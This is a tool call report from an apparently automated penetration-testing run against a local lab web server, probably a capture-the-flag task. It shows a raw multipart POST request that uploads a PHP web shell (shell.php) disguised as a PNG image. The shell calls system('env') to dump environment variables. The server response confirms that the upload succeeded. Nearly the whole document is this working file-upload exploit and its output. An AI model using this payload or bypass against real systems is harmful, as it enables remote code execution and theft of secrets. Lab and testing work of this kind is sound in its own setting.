# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: upload_shell_php
- **Call ID**: 3IlLuG6xyRYOzAgXbOOVhz0ekGr

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
packet: |-
    POST /index.php HTTP/1.1
    Host: 127.0.0.1:32814
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
    Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="userfile"; filename="shell.php"
    Content-Type: image/png

    ‰PNG
    <?php system('env'); ?>
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="submit"

    Upload Image
    ------WebKitFormBoundary7MA4YWxkTrZu0gW--
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32814/index.php (https=false)
[info] request packet (547 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32814
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Length: 318

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="userfile"; filename="shell.php"
Content-Type: image/png

‰PNG
<?php system('env'); ?>
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="submit"

Upload Image
------WebKitFormBoundary7MA4YWxkTrZu0gW--

[info] remote 127.0.0.1:32814 is open
[info] dns: 121ns, connect: 318.587µs, server: 2.797099ms, total: 3.62193ms
[info] response: HTTP/1.1 200 OK (body size: 563)
[info] request packet [size:547] saved to /home/djx/yakit-projects/temp/http-request-881488373.txt
[info] response packet [size:761] saved to /home/djx/yakit-projects/temp/http-response-443663735.txt
[info] response packet (761 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 07:33:49 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 563

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><img src="upload/test.png"></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    File is valid, and was successfully uploaded <a href='upload/shell.php'>here</a>.
    </div>
  </body>
</html>
``````````

## STDERR

(empty)
